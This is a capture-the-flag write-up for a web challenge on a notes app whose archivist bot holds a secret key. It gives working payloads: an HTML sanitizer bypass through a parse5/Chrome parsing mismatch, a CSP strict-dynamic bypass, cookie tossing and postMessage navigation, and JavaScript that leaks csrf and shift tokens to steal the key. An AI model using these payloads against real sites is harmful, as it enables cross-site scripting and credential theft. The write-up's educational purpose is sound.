# OMT

## Summary

the app is Palimpsest, notes written in HTML, and whatever you send to the archive desk gets opened by an "archivist" bot inside an iframe on `render.<host>`. flag = the escrow key. archivist only, and even the archivist needs his csrf token plus a "shift" code to read it

1. `<select><xmp>` is read one way by parse5 (the server side validator) and another way by Chrome 160, with that any HTML gets past the allow list
2. CSP is `nonce + strict-dynamic`, and a `<script>` goes through if its first prepare happens while it's out of the document (the clone into `<selectedcontent>` is what detaches it) and then the adoption agency algorithm puts it back for a prepare one more time, that's where the chall name comes from
3. from the viewer i toss a cookie on `Path=/notes` and send a `postMessage`, the bot lands on my note on the main origin, a meta refresh pushes it to the print view and the same XSS fires there
4. on the print view, archivist csrf out of `/desk`, shift out of the `navigate` event of a `history.go()`, and the key gets posted back as a comment on my note

![notes](img/omt/screen1.png)

## Code analysis

`ESCROW_KEY = process.env.FLAG`, and one route, just one, ever sends it back:

```js
app.get('/api/desk/escrow', asyncRoute(async (req, res) => {
  if (!req.user || req.user.role !== 'archivist') return res.status(404).json({ error: 'not_found' });
  if (!tokensMatch(req.get('x-csrf-token'), req.session.csrf)) return res.status(403).json({ error: 'invalid_csrf' });
  if (!tokensMatch(req.get('x-desk-shift'), req.session.shift)) return res.status(403).json({ error: 'shift_required' });
  await redis.lPush('audit:escrow', JSON.stringify({ by: req.user.name, shift: req.session.shift, ts: Date.now() }));
  await redis.lTrim('audit:escrow', 0, 199);
  res.json({ key: ESCROW_KEY, holder: req.user.name });
}));
```

so i'd need the archivist session, plus its csrf and its shift. the shift is set at login and the only place it ever appears is the redirect URL:

```js
    currentShift().then(shift => {
      req.session.shift = shift.code;
      req.session.shiftStarted = shift.started;
      res.redirect(next === '/notes' ? `/desk?shift=${shift.code}` : next);
```

desk.js reads it back from `location.search`:

![desk.js](img/omt/screen6.png)

in bot/bot.js the bot logs in as archivist, so its first page is `/desk?shift=<code>`, after that it spends 10 s on `/desk/<sid>`, the review page, and that one iframes my note:

```js
<iframe id="submission" class="paper-frame" src="${esc(viewer)}" sandbox="allow-scripts allow-same-origin" referrerpolicy="no-referrer" title="Submission"></iframe>
```

`viewer` = `${req.protocol}://render.${req.get('host')}/v/<token>`, different origin. this viewer and the print view (`/notes/:id/print`) both drop the note body raw in the page:

```js
exports.paper = note => `<header class="paper-head"><h1>${esc(note.title)}</h1><p class="byline">${esc(note.owner)} · ${stamp(note.updated)}</p></header><div class="prose paper-body">${note.body}</div>`;
```

the body arrives in a streamed patch, `<?start name="submission">...<?end>` and later `<template for="submission">` (the new declarative patching thing of Chrome). the CSP is the same on every page:

![csp](img/omt/screen7.png)

### The allow list

each save goes through markup.js, jsdom (parse5 7.3.0) parses the body and anything that's not on the list, element or attribute, gets refused:

```js
  const root = JSDOM.fragment(`${html}<hr data-end>`);
  const end = root.querySelector('hr[data-end]');
  if (!end) return { ok: false, problems: ['The note ends inside an unfinished tag, attribute or comment.'] };
  end.remove();
  const problems = [];
  inspect(root, problems);
```

a plain `<script>` or `<svg>` ends like this:

![validate](img/omt/screen2.png)

`inspect` walks elements only, the comments it never opens. and in a `<select>`, parse5 throws away any start tag it doesn't know and leaves the tokenizer state like it was:

```js
        case html_js_1.TAG_ID.SCRIPT:
        case html_js_1.TAG_ID.TEMPLATE: {
            startTagInHead(p, token);
            break;
        }
        default:
        // Do nothing
```

Chrome 160 has customizable select, it really builds the `<xmp>` inside the select and switches to RAWTEXT. take this

```html
<select><xmp><!--</xmp></select>PAYLOAD--></select>
```

for parse5 there's no `<xmp>`, there's a `<!--`, and the payload is a comment until `-->`. for Chrome the `<!--` is xmp text, `</xmp>` closes the xmp, and the payload gets parsed as normal HTML. only rule, the payload can't contain `-->`, and `<option title="` instead of `<!--` works too (note B uses it), then it's `"` you can't use

### The CSP

so i have a `<script>` in the DOM now, and the CSP kills it. the note i tried:

```html
<select><xmp><!--</xmp></select><script>console.log('one more time '+document.domain)</script>--></select>
```

it saves fine, and the print view says:

![csp block](img/omt/screen11.png)

so i opened Chromium at tag 160.0.8166.0, the version of the bot, to get the exact condition, `third_party/blink/renderer/core/frame/csp/csp_directive_list.cc:772`:

```cpp
  auto* html_script_element = DynamicTo<HTMLScriptElement>(element);
  if (html_script_element &&
      (inline_type == ContentSecurityPolicy::InlineType::kScript ||
       inline_type ==
           ContentSecurityPolicy::InlineType::kScriptSpeculationRules) &&
      !html_script_element->Loader()->IsParserInserted() &&
      CSPDirectiveListAllowDynamic(csp, type)) {
    return true;
  }
```

read it slowly, under `strict-dynamic` an inline HTML script without nonce runs as long as it's not "parser-inserted", whoever made it. can a script from the parser lose that flag? `script_loader.cc` says yes:

```cpp
  bool was_parser_inserted = parser_inserted_;

  parser_inserted_ = false;
```

```cpp
  if (!element_->HasSourceAttribute() && source_text.empty()) {
    return nullptr;
  }

  if (!element_->IsConnected()) {
    return nullptr;
  }
```

`PrepareScript` clears `parser_inserted_` at the top and only puts it back further down, after the type check. empty script or not connected, it returns before that point, and without setting `already_started_` either. you're left with a script never started and no longer parser-inserted. connect it later and `DidNotifySubtreeInsertionsToDocument` calls `PrepareScript` again, this time strict-dynamic says ok

## Exploitation

### Script prepared twice

what i want is a script that the parser prepares while it's out of the document and then puts back in by itself. this does it:

```html
<select><button><selectedcontent><b><option>Z</option><div><script>JS</script></b></selectedcontent></button></select>
```

1. `<option>` gets parsed under `<selectedcontent>`, which is still inside the select, so the select copies it into its selectedcontent, `html_selected_content_element.cc:85`:

```cpp
  VectorOf<Node> nodes;
  if (option) {
    HTMLSelectElement* owner_select = option->OwnerSelectElement();
    CHECK(!owner_select || !owner_select->IsMultiple());
    CloneOptionChildrenForSelectedContent(*option, nodes);
  }

  ReplaceChildren(nodes, ASSERT_NO_EXCEPTION);
```

`ReplaceChildren` wipes selectedcontent, and the `<b>` still open on the parser stack is wiped with it. out of the document, but the parser keeps writing inside

2. `<div><script>` lands in that detached `<b>`. `</script>` triggers `PrepareScript`, the element is not connected, return, and the script stays not started and not parser-inserted

3. `</b>` closes a formatting element at the wrong place, so the adoption agency kicks in, `div` as furthest block and `selectedcontent` as common ancestor, a connected one. `InsertAlreadyParsedChild` reinserts the div (`html_construction_site.cc:1102`), the script is connected again, second prepare, CSP ok

careful to keep the option outside of the div, otherwise its reinsert triggers the clone again and the div is gone before the script runs. full note in the editor:

![one more time editor](img/omt/screen12.png)

the validator lets it through:

![saved](img/omt/screen13.png)

print view on the main origin, it runs, and no CSP error now:

![one more time console](img/omt/screen14.png)

on my final note the elements panel shows the div back under selectedcontent, script inside:

![elements](img/omt/screen8.png)

### From the viewer to the main origin

but in the bot my JS is on `render.<host>`, not on the origin of the review page, inside a sandboxed iframe with no `allow-top-navigation` and no `allow-popups`. the one thing listening to the iframe is review.js:

![review.js](img/omt/screen5.png)

a `{type:'open', href:'/notes/<16 hex>'}` message from the viewer is enough to move the top window on a note. except `/notes/:id` is owner only, and the bot is the archivist, not me

what saves it is that `render.<host>` is a subdomain of `<host>`, the viewer can write a cookie with `Domain=<host>`. so my session, on `Path=/notes`:

```js
document.cookie='psid=<my session>; Domain='+h.slice(7)+'; Path=/notes'
```

Chrome puts the longest path first, on `/notes/...` the header is `psid=mine; psid=archivist`, express-session picks the first, and the bot opens my note B with my session. for `/desk`, `/api/...` and everything else only the archivist cookie goes

note.js puts B in the page with `innerHTML`. scripts are dead this way, but a `<meta http-equiv=refresh>` inserted like that still fires in Chrome, so B redirects the bot to the print view of my note A, body streamed raw, same trick again:

![note B](img/omt/screen3.png)

### Csrf, shift, key

`/notes/A/print` is rendered for my session, but a `fetch('/desk')` from it leaves with the archivist one, and his csrf is right there in `<meta name="csrf-token">` of the response

the shift now. it's still in the tab history, `/desk?shift=...`, `navigation.entries()` has the entry but its `url` is `null`, and every page sends `Referrer-Policy: no-referrer`. the leak is `history.go(-k)`, my page gets a `navigate` event and `e.destination.url` is in clear

no way to cancel that traversal, and in the bot the bfcache brings the page back before a `location.replace` from the handler can win. not a big deal, everyone shares the same shift during one hour:

```js
async function currentShift() {
  const fresh = `${crypto.randomBytes(16).toString('hex')}:${Date.now()}`;
  await redis.set('desk:shift', fresh, { NX: true, EX: 3600 });
```

so i split it in two submissions. the first one just leaks the shift as a comment on my note (keepalive `fetch`, the archivist can comment on any note through `/api/notes/:id/comments`). the second one comes with the shift hardcoded and goes straight to `/api/desk/escrow`

one JS for both, viewer and print view, it branches on the host:

```js
(async()=>{const h=location.hostname;if(h.startsWith('render.')){document.cookie='psid=__PSID__; Domain='+h.slice(7)+'; Path=/notes';parent.postMessage({type:'open',href:'/notes/__B__'},'*');return}
const n=location.pathname.split('/')[2];const d=await(await fetch('/desk')).text();const c=d.match(/csrf-token. content=.([a-f0-9]+)/)[1];
const p=(t,k)=>fetch('/api/notes/'+n+'/comments',{method:'POST',keepalive:!!k,headers:{'x-csrf-token':c,'content-type':'application/json'},body:JSON.stringify({text:t})});
const s=new URLSearchParams(location.search).get('s')||'__S0__';
if(s){const r=await fetch('/api/desk/escrow',{headers:{'x-csrf-token':c,'x-desk-shift':s}});await p('escrow '+await r.text());return}
const k=+(new URLSearchParams(location.search).get('k')||1);if(k>6)return;navigation.addEventListener('navigate',e=>{if(e.navigationType!='traverse')return;const m=/shift=([a-f0-9]+)/.exec(e.destination.url);if(m){p('shift '+m[1],1);location.replace(location.pathname+'?s='+m[1])}else location.replace(location.pathname+'?k='+(k+1))});history.go(-k)})()
```

`history.go(-k)` begins with k at 1 and each retry goes one entry further back, the shift entry is not at a fixed place since in the bot flow the navigations before `load` are replace navigations

here is A on the instance, the version for the second submission:

![note A](img/omt/screen4.png)

i opened the print view of A in my Brave, the script fires on the main origin and `/desk`, `/api/desk/escrow` and the comment all leave from it. for me `/desk` and escrow are 404, normal, i'm not the archivist:

![network](img/omt/screen9.png)

## Steps to reproduce

1. make an account and take the value of your `psid` cookie in devtools
2. new note A, any content, note its id in the URL
3. new note B with the body below, replace `<A>` by the id of A:

```html
<select><xmp><option title="</xmp></select><meta http-equiv='refresh' content='0;url=/notes/<A>/print'>"></select>
```

4. back on A, paste this body with the JS from above inside, `__PSID__` your cookie, `__B__` the id of B, `__S0__` left empty:

```html
<select><xmp><!--</xmp></select><select><button><selectedcontent><b><option>Z</option><div><script>JS</script></b></selectedcontent></button></select>--></select>
```

5. on A, hit "Send to archive desk"
6. around 20 s later reload A, Archive desk left a comment `shift <code>`
7. edit A once more, same body but `__S0__` set to that code
8. after the 30 s cooldown, "Send again"
9. reload A after around 20 s

both comments of the bot on A:

![flag](img/omt/screen10.png)

```text
nite{...}
```
